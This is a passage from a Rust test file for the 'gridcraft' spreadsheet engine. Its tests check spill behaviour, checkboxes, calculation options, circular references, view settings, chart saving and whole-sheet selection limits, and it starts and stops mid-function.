    record(&mut book, 131, &[]); // BeginBook
    record(&mut book, 143, &[]); // BeginBundleShs
    let mut bundle = vec![0; 4]; // Visible
    bundle.extend(1u32.to_le_bytes());
    bundle.extend(wide("rId1"));
    bundle.extend(wide("Imported"));
    record(&mut book, 156, &bundle);
    record(&mut book, 144, &[]);
    record(&mut book, 132, &[]);
    let mut sheet = vec![];
    record(&mut sheet, 129, &[]); // BeginSheet
    record(&mut sheet, 145, &[]); // BeginSheetData
    record(&mut sheet, 0, &[0; 17]); // Row 0, no spans
    let mut numeric = vec![0; 8]; // A1, default style
    numeric.extend(42.0f64.to_le_bytes());
    numeric.extend([0; 2]); // Formula flags
    numeric.extend(3u32.to_le_bytes());
    numeric.extend([0x1e, 42, 0]); // PtgInt(42)
    numeric.extend(0u32.to_le_bytes());
    record(&mut sheet, 9, &numeric); // FmlaNum
    let mut text = 1u32.to_le_bytes().to_vec(); // B1
    text.extend(0u32.to_le_bytes());
    text.extend(wide("Original data"));
    record(&mut sheet, 6, &text);
    record(&mut sheet, 146, &[]);
    record(&mut sheet, 130, &[]);
    let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
    let types = br#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/xl/workbook.bin" ContentType="application/vnd.ms-excel.sheet.binary.macroEnabled.main"/><Override PartName="/xl/worksheets/sheet1.bin" ContentType="application/vnd.ms-excel.worksheet"/></Types>"#;
    let rels = br#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.bin"/></Relationships>"#;
    let book_rels = br#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.bin"/></Relationships>"#;
    for (name, data) in [
        ("[Content_Types].xml", types.as_slice()),
        ("_rels/.rels", rels.as_slice()),
        ("xl/_rels/workbook.bin.rels", book_rels.as_slice()),
        ("xl/workbook.bin", book.as_slice()),
        ("xl/worksheets/sheet1.bin", sheet.as_slice()),
    ] {
        zip.start_file(name, zip::write::SimpleFileOptions::default()).unwrap();
        zip.write_all(data).unwrap();
    }
    zip.finish().unwrap().into_inner()
}

#[test]
fn replacing_a_spilling_formula_clears_its_spill() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "=SEQUENCE(3)"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=SUM(A1:A3)"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "2"})).unwrap();
    assert_eq!((v(&s, "A2"), v(&s, "A3"), v(&s, "B1")), (Value::Empty, Value::Empty, Value::Number(2.0)));
    s.execute("cell.set", json!({"cell": "A1", "input": "=SEQUENCE(3)"})).unwrap();
    s.execute("edit.clearContents", json!({"range": "A1"})).unwrap();
    assert_eq!((v(&s, "A2"), v(&s, "B1")), (Value::Empty, Value::Number(0.0)));
}

#[test]
fn clearing_a_spill_past_65536_cells_updates_a_late_dependent() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "=SEQUENCE(65537)"})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "=A65536"})).unwrap();
    s.execute("cell.set", json!({"cell": "C2", "input": "=A65537"})).unwrap();
    assert_eq!(v(&s, "C2"), Value::Number(65537.0));
    s.execute("cell.set", json!({"cell": "A1", "input": "5"})).unwrap();
    assert_eq!((v(&s, "C1"), v(&s, "C2")), (Value::Number(0.0), Value::Number(0.0)));
}

#[test]
fn range_ending_in_index_recalculates() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "B6", "input": "=SUM(C3:INDEX(B9:C11,2,2))"})).unwrap();
    s.execute("cell.set", json!({"cell": "C5", "input": "2"})).unwrap();
    assert_eq!(v(&s, "B6"), Value::Number(2.0));
}

#[test]
fn structural_edits_move_spills_with_their_formula() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A5", "input": "=SEQUENCE(3)"})).unwrap();
    s.execute("home.deleteRows", json!({"rows": "1:1"})).unwrap();
    let col = |s: &Session| (4..=7).map(|r| v(s, &format!("A{r}"))).collect::<Vec<_>>();
    assert_eq!(col(&s), [Value::Number(1.0), Value::Number(2.0), Value::Number(3.0), Value::Empty]);
    s.execute("home.deleteRows", json!({"rows": "4:4"})).unwrap();
    assert_eq!(col(&s), [Value::Empty, Value::Empty, Value::Empty, Value::Empty]);
}

#[test]
fn clearing_a_distant_blocker_unblocks_the_spill() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "=SEQUENCE(100)"})).unwrap();
    s.execute("cell.set", json!({"cell": "A90", "input": "x"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Error(gridcraft_core::CellError::Spill));
    s.execute("edit.clearContents", json!({"range": "A90"})).unwrap();
    assert_eq!((v(&s, "A1"), v(&s, "A100")), (Value::Number(1.0), Value::Number(100.0)));
}

#[test]
fn a_spill_that_goes_away_unblocks_another() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "F8", "input": "=SEQUENCE(5)"})).unwrap();
    s.execute("cell.set", json!({"cell": "E10", "input": "=SEQUENCE(1,3)"})).unwrap();
    assert_eq!(v(&s, "E10"), Value::Error(gridcraft_core::CellError::Spill));
    // Blocking F8's array frees F10 for E10's.
    s.execute("cell.set", json!({"cell": "F9", "input": "0"})).unwrap();
    assert_eq!(v(&s, "F8"), Value::Error(gridcraft_core::CellError::Spill));
    assert_eq!((v(&s, "E10"), v(&s, "G10")), (Value::Number(1.0), Value::Number(3.0)));
}

#[test]
fn a_contested_spill_area_stays_with_its_array_after_reopening() {
    // F13's array wants F14:G14, which C14's array already fills, so F13 is #SPILL!. The file
    // can only cache #VALUE! for it; reopening (which recalculates) used to hand the area to F13
    // for coming first in reading order.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "C14", "input": "=SEQUENCE(1,7)"})).unwrap();
    s.execute("cell.set", json!({"cell": "F13", "input": "=SEQUENCE(5,2)"})).unwrap();
    assert_eq!(v(&s, "F13"), Value::Error(gridcraft_core::CellError::Spill));
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    s.execute("file.open", json!({"name": "contested.xlsx", "base64": saved["base64"]})).unwrap();
    assert_eq!(v(&s, "F13"), Value::Error(gridcraft_core::CellError::Spill));
    assert_eq!((v(&s, "C14"), v(&s, "G14"), v(&s, "I14")), (Value::Number(1.0), Value::Number(5.0), Value::Number(7.0)));
}

#[test]
fn an_array_reading_another_arrays_spill_is_updated() {
    // G5 is evaluated before D11 in the same pass, so it first reads D11's old spill.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "D11", "input": "=SEQUENCE(1,3,A1)"})).unwrap();
    s.execute("cell.set", json!({"cell": "G5", "input": "=UNIQUE(VSTACK(F9:F12,A1))"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "10"})).unwrap();
    assert_eq!((v(&s, "G6"), v(&s, "G7")), (Value::Number(12.0), Value::Number(10.0)));
    s.execute("formulas.calculateNow", json!({})).unwrap();
    assert_eq!((v(&s, "G6"), v(&s, "G7")), (Value::Number(12.0), Value::Number(10.0)));
}

#[test]
fn indirect_reads_a_spill_laid_out_in_the_same_pass() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "F5", "input": "=SEQUENCE(2,2,7)"})).unwrap();
    s.execute("home.insertRows", json!({"rows": "3:3"})).unwrap();
    s.execute("cell.set", json!({"cell": "E5", "input": "=INDIRECT(\"F7\")"})).unwrap();
    assert_eq!(v(&s, "E5"), Value::Number(9.0));
    s.execute("formulas.calculateNow", json!({})).unwrap();
    assert_eq!(v(&s, "E5"), Value::Number(9.0));
}

#[test]
fn inserting_rows_lays_out_spills_where_the_formulas_moved() {
    // D1's array grows with the inserted rows to D1:D10 and C10's array moves down to C12:E14:
    // the area C10:E12 it filled before the insertion blocks neither of them.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "D1", "input": "=SEQUENCE(ROWS(A2:A9))"})).unwrap();
    s.execute("cell.set", json!({"cell": "C8", "input": "=1"})).unwrap();
    s.execute("cell.set", json!({"cell": "C10", "input": "=SEQUENCE(3,3)"})).unwrap();
    s.execute("home.insertRows", json!({"rows": "3:4"})).unwrap();
    assert_eq!((v(&s, "D1"), v(&s, "D10")), (Value::Number(1.0), Value::Number(10.0)));
    assert_eq!((v(&s, "C12"), v(&s, "D12"), v(&s, "E14")), (Value::Number(1.0), Value::Number(2.0), Value::Number(9.0)));
}

#[test]
fn every_command_survives_empty_params() {
    let mut s = Session::new();
    s.execute("file.new", json!({"sample": "sales"})).unwrap();
    for spec in crate::command_specs() {
        if matches!(
            spec.id,
            "file.close" | "window.close" | "file.open" | "file.save" | "file.saveAs" | "file.exportCsv" | "file.exportHtml" | "insert.picture"
        ) {
            continue;
        }
        let _ = s.execute(spec.id, json!({}));
        let _ = s.execute(spec.id, json!([1, 2]));
        let _ = s.execute(spec.id, json!({"range": "ZZZ999999999", "cell": "", "sheet": 99}));
    }
}

#[test]
fn non_object_params_do_not_panic_in_wrapper_commands() {
    // Issue #516.
    for cmd in ["pageLayout.themeColors", "pageLayout.background", "home.drawBorder"] {
        for params in [json!([]), json!(5), json!("x"), json!(true)] {
            let mut s = s();
            let r = s.execute(cmd, params.clone());
            assert!(!matches!(r, Err(crate::EngineError::Internal(..))), "{cmd} {params}: {r:?}");
        }
    }
    // A saved script step forwards its params unchanged into the same call.
    let mut s = s();
    s.execute("automate.newScript", json!({"name": "bad", "commands": [{"command": "home.drawBorder", "params": []}]})).unwrap();
    let r = s.execute("automate.runScript", json!({"name": "bad"}));
    assert!(!matches!(r, Err(crate::EngineError::Internal(..))), "script: {r:?}");
}

fn fmt_of(s: &Session, a: &str) -> String {
    let wb = &s.doc().unwrap().wb;
    let sh = wb.active().unwrap();
    wb.styles.get(sh.style_id(CellRef::parse(a).unwrap())).num_fmt.as_str().to_string()
}

#[test]
fn checkboxes_keep_values_toggle_and_delete_in_two_passes() {
    // Issue #196.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "B1", "input": "hi"})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "TRUE"})).unwrap();
    s.execute("insert.checkbox", json!({"range": "A1:B2"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Bool(false), "an empty cell starts unchecked");
    assert_eq!(v(&s, "B1"), Value::from("hi"), "other values stay");
    s.execute("cell.toggleCheckbox", json!({"cell": "A1"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Bool(true));
    // Space over a selection toggles only checkbox cells; an emptied checkbox counts as FALSE.
    s.execute("cell.set", json!({"cell": "A2", "input": ""})).unwrap();
    s.execute("selection.set", json!({"range": "A2:C2"})).unwrap();
    s.execute("cell.toggleCheckbox", json!({})).unwrap();
    assert_eq!(v(&s, "A2"), Value::Bool(true));
    s.execute("selection.set", json!({"range": "C1"})).unwrap();
    s.execute("cell.toggleCheckbox", json!({})).unwrap();
    assert_eq!(v(&s, "C1"), Value::Bool(true), "a plain TRUE is not a checkbox");
    // Delete: checked boxes are unchecked first, then the boxes go.
    s.execute("edit.clearContents", json!({"range": "A1:A2"})).unwrap();
    assert_eq!((v(&s, "A1"), v(&s, "A2")), (Value::Bool(false), Value::Bool(false)));
    assert_eq!(fmt_of(&s, "A1"), "checkbox");
    s.execute("edit.clearContents", json!({"range": "A1:A2"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Empty);
    assert_ne!(fmt_of(&s, "A1"), "checkbox");
    // Clear Formats removes the box and keeps the value (B2 was checked by the selection toggle).
    s.execute("edit.clearFormats", json!({"range": "B2"})).unwrap();
    assert_eq!(v(&s, "B2"), Value::Bool(true));
    assert_ne!(fmt_of(&s, "B2"), "checkbox");
}

/// A checked box in a row the filter hides doesn't hold back Delete on the boxes showing, and
/// stays as it is (#1419).
#[test]
fn delete_on_filtered_checkboxes_skips_the_hidden_rows() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Status"], ["on"], ["off"], ["on"]]})).unwrap();
    s.execute("insert.checkbox", json!({"range": "B2:B4"})).unwrap();
    s.execute("cell.toggleCheckbox", json!({"cell": "B3"})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "A", "values": ["on"]})).unwrap();
    s.execute("edit.clearContents", json!({"range": "B2:B4"})).unwrap();
    assert_ne!(fmt_of(&s, "B2"), "checkbox", "the unchecked boxes showing are removed at once");
    assert_ne!(fmt_of(&s, "B4"), "checkbox");
    assert_eq!(fmt_of(&s, "B3"), "checkbox");
    assert_eq!(v(&s, "B3"), Value::Bool(true));
}

#[test]
fn checkboxes_survive_xlsx_as_cell_controls() {
    let mut s = s();
    s.execute("insert.checkbox", json!({"range": "A1:A2"})).unwrap();
    s.execute("cell.toggleCheckbox", json!({"cell": "A1"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "0.5"})).unwrap();
    reopen(&mut s);
    assert_eq!(fmt_of(&s, "A1"), "checkbox");
    assert_eq!(fmt_of(&s, "A2"), "checkbox");
    assert_eq!(fmt_of(&s, "B1"), "General");
    assert_eq!(v(&s, "A1"), Value::Bool(true));
    assert_eq!(v(&s, "A2"), Value::Bool(false));
}

#[test]
fn file_options_reports_settings_and_asks_for_the_options_page() {
    let mut s = Session::new();
    // No workbook: nothing to report, but still no error.
    assert_eq!(s.execute("file.options", json!({})).unwrap(), json!({"calculation": null}));
    s.take_ui_requests();
    s.new_workbook();
    s.execute("formulas.calculationOptions", json!({"mode": "manual", "iterative": true})).unwrap();
    let before = s.active().unwrap().wb.clone();
    let r = s.execute("file.options", json!({})).unwrap();
    assert_eq!(r["calculation"]["mode"], "manual");
    assert_eq!(r["calculation"]["iterative"], true);
    assert!(matches!(s.take_ui_requests().as_slice(), [crate::UiRequest::Dialog(name, _)] if name == "options"));
    assert_eq!(s.active().unwrap().wb, before, "Options never changes the workbook");
}

/// Ctrl+8 hides and shows the outline symbols; it's undoable and a sheet setting.
#[test]
fn show_outline_symbols_toggles() {
    let mut s = s();
    let on = |s: &Session| s.active().unwrap().wb.active().unwrap().show_outline_symbols;
    assert!(on(&s));
    assert_eq!(s.execute("view.showOutlineSymbols", json!({})).unwrap(), json!({"on": false}));
    assert!(!on(&s));
    s.execute("edit.undo", json!({})).unwrap();
    assert!(on(&s));
    s.execute("view.showOutlineSymbols", json!({"on": false})).unwrap();
    reopen(&mut s);
    assert!(!on(&s));
}

/// Show page breaks (Excel: Options › Advanced, per worksheet): off on a new sheet, turned on by
/// Page Break Preview and kept in Normal view, switched without making the workbook dirty.
#[test]
fn page_break_preview_turns_on_show_page_breaks_for_its_sheet() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Two"})).unwrap();
    let wb = s.doc().unwrap().wb.clone();
    s.doc_mut().unwrap().saved = wb;
    let on = |s: &Session, name: &str| s.active().unwrap().wb.sheets.iter().find(|x| x.name == name).unwrap().show_page_breaks;
    assert!(!on(&s, "Two"));
    s.execute("view.pageBreakPreview", json!({})).unwrap();
    s.execute("view.normal", json!({})).unwrap();
    assert!(on(&s, "Two"), "Normal view keeps the page breaks Page Break Preview showed");
    assert!(!on(&s, "Sheet1"), "only the previewed sheet");
    assert_eq!(s.execute("view.showPageBreaks", json!({})).unwrap(), json!({"on": false}));
    assert!(!on(&s, "Two"));
    assert_eq!(s.execute("view.showPageBreaks", json!({"on": true})).unwrap(), json!({"on": true}));
    assert!(on(&s, "Two"));
    assert!(!s.doc().unwrap().is_dirty(), "a display option, not an edit");
}

/// Undo and redo swap in another snapshot of the workbook; the page breaks shown stay as they are
/// (a display option isn't undone), matched by sheet name.
#[test]
fn undo_and_redo_keep_show_page_breaks() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    s.execute("view.pageBreakPreview", json!({})).unwrap();
    s.execute("view.normal", json!({})).unwrap();
    let on = |s: &Session| s.active().unwrap().wb.active().unwrap().show_page_breaks;
    assert!(on(&s));
    s.execute("edit.undo", json!({})).unwrap();
    assert!(on(&s), "undoing the typing leaves the page breaks on");
    s.execute("view.showPageBreaks", json!({"on": false})).unwrap();
    s.execute("edit.redo", json!({})).unwrap();
    assert!(!on(&s), "redo doesn't bring back the snapshot's page breaks either");
    assert!(s.active().unwrap().wb.active().unwrap().cell(CellRef::new(0, 0)).is_some(), "the redo itself happened");
}

/// Undoing a rename brings back a sheet name the current workbook doesn't have: its page breaks
/// stay as the snapshot has them, not off.
#[test]
fn undoing_a_rename_keeps_show_page_breaks() {
    let mut s = s();
    s.execute("view.pageBreakPreview", json!({})).unwrap();
    s.execute("view.normal", json!({})).unwrap();
    s.execute("sheet.rename", json!({"name": "Renamed"})).unwrap();
    let on = |s: &Session| s.active().unwrap().wb.active().unwrap().show_page_breaks;
    assert!(on(&s));
    s.execute("view.showPageBreaks", json!({"on": false})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_ne!(s.active().unwrap().wb.active().unwrap().name, "Renamed", "the rename was undone");
    assert!(!on(&s), "the current setting survives the undone rename");
    s.execute("edit.redo", json!({})).unwrap();
    assert!(!on(&s), "the current setting survives the redone rename");
}

/// A grouped rename can reuse another sheet's name. View state follows identity, not that name.
#[test]
fn grouped_renames_keep_page_breaks_on_the_same_sheets() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Two"})).unwrap();
    s.grouped("Rename sheets", |s| {
        s.execute("sheet.rename", json!({"sheet": "Sheet1", "name": "Temp"}))?;
        s.execute("sheet.rename", json!({"sheet": "Two", "name": "Sheet1"}))?;
        Ok(())
    })
    .unwrap();
    s.execute("view.showPageBreaks", json!({"sheet": "Temp", "on": true})).unwrap();
    let on = |s: &Session, name: &str| s.active().unwrap().wb.sheets.iter().find(|sh| sh.name == name).unwrap().show_page_breaks;
    s.execute("edit.undo", json!({})).unwrap();
    assert!(on(&s, "Sheet1"));
    assert!(!on(&s, "Two"));
    s.execute("edit.redo", json!({})).unwrap();
    assert!(on(&s, "Temp"));
    assert!(!on(&s, "Sheet1"));
}

fn reopen(s: &mut Session) {
    let r = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let b64 = r["base64"].as_str().unwrap().to_string();
    s.execute("file.open", json!({"name": "x.xlsx", "base64": b64})).unwrap();
}

#[test]
fn calculation_options_enable_iterative_calculation() {
    let mut s = s();
    let near = |s: &Session, a: &str, want: f64| {
        let got = v(s, a).as_f64().unwrap_or(f64::NAN);
        assert!((got - want).abs() < 0.002, "{a} = {:?}", v(s, a));
    };
    s.execute("cell.set", json!({"cell": "A1", "input": "=(A2+10)/2"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "=A1"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Error(gridcraft_core::CellError::Circ));
    assert!(!s.doc().unwrap().calc.circular.is_empty());
    // Switching it on recalculates the loop.
    let r = s.execute("formulas.calculationOptions", json!({"iterative": true})).unwrap();
    assert_eq!(r, json!({"mode": "Automatic", "iterative": true, "maxIterations": 100, "maxChange": 0.001, "precisionAsDisplayed": false}));
    near(&s, "A1", 10.0);
    near(&s, "A2", 10.0);
    assert!(s.doc().unwrap().calc.circular.is_empty());
    // Empty params change nothing and report the settings.
    let r = s.execute("formulas.calculationOptions", json!({})).unwrap();
    assert_eq!(r["iterative"], true);
    // Limits are kept within Excel's: 1–32767 iterations, a non-negative change.
    let r = s.execute("formulas.calculationOptions", json!({"maxIterations": 0, "maxChange": -0.5})).unwrap();
    assert_eq!((r["maxIterations"].as_u64(), r["maxChange"].as_f64()), (Some(1), Some(0.5)));
    let r = s.execute("formulas.calculationOptions", json!({"maxIterations": 100000, "maxChange": 0.0001})).unwrap();
    assert_eq!((r["maxIterations"].as_u64(), r["maxChange"].as_f64()), (Some(32767), Some(0.0001)));
    // Saved with the workbook.
    reopen(&mut s);
    let calc = s.doc().unwrap().wb.calc.clone();
    assert_eq!((calc.iterative, calc.max_iterations, calc.max_change), (true, 32767, 0.0001));
    near(&s, "A1", 10.0);
    // Undo brings the previous settings back.
    s.execute("formulas.calculationOptions", json!({"iterative": false})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Error(gridcraft_core::CellError::Circ));
    s.execute("edit.undo", json!({})).unwrap();
    assert!(s.doc().unwrap().wb.calc.iterative);
    near(&s, "A1", 10.0);
}

#[test]
fn error_checking_quotes_sheet_names_in_circular_references() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Bob's Q1"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "=B2+1"})).unwrap();
    let r = s.execute("formulas.errorChecking", json!({})).unwrap();
    assert_eq!(r["circular"], json!(["'Bob''s Q1'!B2"]));
    // The reference reads back in a formula and in Go To.
    let reference = r["circular"][0].as_str().unwrap().to_string();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": format!("=ROW({reference})")})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(2.0));
    s.execute("edit.goTo", json!({"reference": reference})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!((d.wb.active_sheet(), d.selection.active.a1()), (1, "B2".to_string()));
}

/// Undo and redo put cells back without calculating them; the circular references listed are
/// those of the restored cells.
#[test]
fn undo_and_redo_list_the_circular_references_of_the_restored_cells() {
    let mut s = s();
    let listed = |s: &Session| s.doc().unwrap().calc.circular.iter().map(|(si, c)| (*si, c.a1())).collect::<Vec<_>>();
    s.execute("cell.set", json!({"cell": "A5", "input": "=A5+1"})).unwrap();
    assert_eq!(listed(&s), vec![(0, "A5".to_string())]);
    s.execute("home.insertRows", json!({"rows": "2"})).unwrap();
    assert_eq!(listed(&s), vec![(0, "A6".to_string())]);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(listed(&s), vec![(0, "A5".to_string())]);
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(listed(&s), vec![(0, "A6".to_string())]);
    // Undoing the loop itself lists none.
    s.execute("edit.undo", json!({"steps": 2})).unwrap();
    assert!(listed(&s).is_empty());
}

fn chart_data(s: &mut Session) {
    s.execute(
        "range.setValues",
        json!({"range": "A1", "values": [["", "Open", "High", "Low", "Close"], ["Mon", 10, 14, 9, 12], ["Tue", 12, 15, 11, 14], ["Wed", 14, 16, 10, 11], ["Thu", 11, 13, 8, 9], ["Fri", 9, 12, 7, 11], ["Sat", 11, 15, 10, 14]]}),
    )
    .unwrap();
}

#[test]
fn new_charts_paint_theme_colors_and_keep_explicit_series_colors_after_saving() {
    use gridcraft_chart::{ApproxMeasure, Prim, Rgba, render, resolve, series_color};
    use gridcraft_model::{Chart, Color, Workbook};

    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Month", "Plan", "Actual"], ["Jan", 4, 7], ["Feb", 6, 3]]})).unwrap();
    s.execute("insert.chart", json!({"type": "column", "range": "A1:C3"})).unwrap();

    let assert_fills = |wb: &Workbook, chart: &Chart, expected: [Rgba; 2]| {
        let data = resolve(wb, wb.active_sheet(), chart);
        assert_eq!(data.series.iter().map(|s| s.color).collect::<Vec<_>>(), expected);
        let prims = render(chart, &data, 400.0, 300.0, &ApproxMeasure);
        for color in expected {
            assert!(prims.iter().any(|p| matches!(p, Prim::Rect { fill: Some(fill), .. } if *fill == color)), "{color:?} was not painted");
        }
    };

    let wb = &s.doc().unwrap().wb;
    let chart = &wb.active().unwrap().charts[0];
    let theme_colors = [series_color(&wb.theme, 0), series_color(&wb.theme, 1)];
    assert_ne!(theme_colors[0], theme_colors[1]);
    assert_fills(wb, chart, theme_colors);

    // An explicitly selected grayscale style must still keep its own palette.
    let mut grayscale = chart.clone();
    grayscale.style = 1;
    let gray = resolve(wb, wb.active_sheet(), &grayscale);
    assert!(gray.series.iter().all(|s| s.color[0] == s.color[1] && s.color[1] == s.color[2]));

    let custom = "#B12769";
    let expected = [[0xB1, 0x27, 0x69, 0xFF], theme_colors[1]];
    s.execute("chart.formatSelection", json!({"series": 0, "color": custom})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let chart = &wb.active().unwrap().charts[0];
    assert_eq!(chart.series[0].color, Color::from_hex(custom));
    assert_fills(wb, chart, expected);

    reopen(&mut s);
    let wb = &s.doc().unwrap().wb;
    let chart = &wb.active().unwrap().charts[0];
    assert_eq!(chart.series[0].color, Color::from_hex(custom));
    assert_fills(wb, chart, expected);
}

#[test]
fn every_chart_kind_survives_xlsx() {
    use gridcraft_model::ChartKind;
    let kinds = [
        ("combo", ChartKind::Combo),
        ("stock", ChartKind::Stock),
        ("histogram", ChartKind::Histogram),
        ("pareto", ChartKind::Pareto),
        ("boxWhisker", ChartKind::BoxWhisker),
        ("waterfall", ChartKind::Waterfall),
        ("funnel", ChartKind::Funnel),
        ("treemap", ChartKind::Treemap),
        ("sunburst", ChartKind::Sunburst),
        ("column", ChartKind::ColumnClustered),
        ("line", ChartKind::Line),
        ("scatter", ChartKind::Scatter),
    ];
    for (t, kind) in kinds {
        let mut s = s();
        chart_data(&mut s);
        s.execute("insert.chart", json!({"type": t, "range": "A1:E7", "title": "Week"})).unwrap();
        let before = s.doc().unwrap().wb.active().unwrap().charts[0].clone();
        assert_eq!(before.kind, kind);
        reopen(&mut s);
        assert!(s.doc().unwrap().wb.names.is_empty(), "{t}");
        let after = &s.doc().unwrap().wb.active().unwrap().charts[0];
        assert_eq!(after.kind, kind, "{t}");
        assert_eq!(after.title.as_deref(), Some("Week"), "{t}");
        assert_eq!(after.series.len(), before.series.len(), "{t}");
        for (a, b) in after.series.iter().zip(&before.series) {
            assert_eq!((&a.name, &a.values, &a.color), (&b.name, &b.values, &b.color), "{t}");
            // A histogram bins its values; it has no categories in the file.
            if kind != ChartKind::Histogram {
                assert_eq!(a.categories, b.categories, "{t}");
            }
        }
    }
}

#[test]
fn pareto_chart_has_no_legend() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Item", "Count"], ["A", 3], ["B", 2], ["C", 1]]})).unwrap();
    s.execute("insert.chart", json!({"type": "pareto", "range": "A1:B4"})).unwrap();
    let c = &s.doc().unwrap().wb.active().unwrap().charts[0];
    assert_eq!(c.kind, gridcraft_model::ChartKind::Pareto);
    assert_eq!(c.legend, gridcraft_model::LegendPos::None);
}

#[test]
fn chart_set_doughnut_hole_and_angle() {
    let mut s = s();
    chart_data(&mut s);
    s.execute("insert.chart", json!({"type": "doughnut", "range": "A1:B7"})).unwrap();
    s.execute("chart.set", json!({"holeSize": 5, "firstSliceAngle": 400})).unwrap();
    s.execute("chart.set", json!({"holeSize": 200})).unwrap();
    let c = s.doc().unwrap().wb.active().unwrap().charts[0].clone();
    assert_eq!((c.hole_size, c.first_slice_angle), (90, 40));
    s.execute("chart.set", json!({"holeSize": 25, "firstSliceAngle": 180})).unwrap();
    reopen(&mut s);
    let c = &s.doc().unwrap().wb.active().unwrap().charts[0];
    assert_eq!((c.kind, c.hole_size, c.first_slice_angle), (gridcraft_model::ChartKind::Doughnut, 25, 180));
}

#[test]
fn scatter_of_two_columns_is_one_series_with_the_first_as_x() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["X", "Y"], [1, 10], [2, 20], [3, 30]]})).unwrap();
    s.execute("insert.chart", json!({"type": "scatter", "range": "A1:B4"})).unwrap();
    let c = s.doc().unwrap().wb.active().unwrap().charts[0].clone();
    assert_eq!(c.series.len(), 1);
    assert_eq!(c.series[0].values, "Sheet1!$B$2:$B$4");
    assert_eq!(c.series[0].categories.as_deref(), Some("Sheet1!$A$2:$A$4"));
    // Select Data on the scatter chart and Switch Row/Column rebuild the series the same way.
    s.execute("chart.selectData", json!({"range": "A2:B4"})).unwrap();
    let c = s.doc().unwrap().wb.active().unwrap().charts[0].clone();
    assert_eq!(c.series.len(), 1);
    assert_eq!(c.series[0].categories.as_deref(), Some("Sheet1!$A$2:$A$4"));
    s.execute("range.setValues", json!({"range": "D1", "values": [[1, 2, 3, 4], [10, 20, 30, 40]]})).unwrap();
    s.execute("chart.selectData", json!({"range": "D1:G2"})).unwrap();
    s.execute("chart.switchRowColumn", json!({})).unwrap();
    s.execute("chart.switchRowColumn", json!({})).unwrap();
    let c = s.doc().unwrap().wb.active().unwrap().charts[0].clone();
    assert!(c.by_rows);
    assert_eq!(c.series.len(), 1);
    assert_eq!(c.series[0].values, "Sheet1!$D$2:$G$2");
    assert_eq!(c.series[0].categories.as_deref(), Some("Sheet1!$D$1:$G$1"));
}

#[test]
fn whole_sheet_selection_stays_within_the_data() {
    // On an empty sheet with everything selected these filled or scanned every cell of the
    // sheet, running out of memory or time.
    let mut s = s();
    s.execute("edit.selectAll", json!({})).unwrap();
    for cmd in ["edit.fillDown", "edit.fillRight", "edit.fillUp", "edit.fillLeft", "data.removeDuplicates"] {
        s.execute(cmd, json!({})).unwrap();
    }
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2], [3, 4], [5, 6]]})).unwrap();
    s.execute("selection.set", json!({"range": "A1:XFD1048576"})).unwrap();
    s.execute("edit.fillUp", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(5.0));
    assert!(s.execute("edit.fillDown", json!({"range": "A1:Z1000000"})).is_err(), "too large to fill");
    assert!(s.execute("edit.autoFill", json!({"source": "A1:XFD1048576", "target": "A1"})).is_err(), "too large to fill");
    s.execute("range.setValues", json!({"range": "D1", "values": [[1], [1], [2]]})).unwrap();
    let r = s.execute("data.removeDuplicates", json!({"range": "D:D", "header": false})).unwrap();
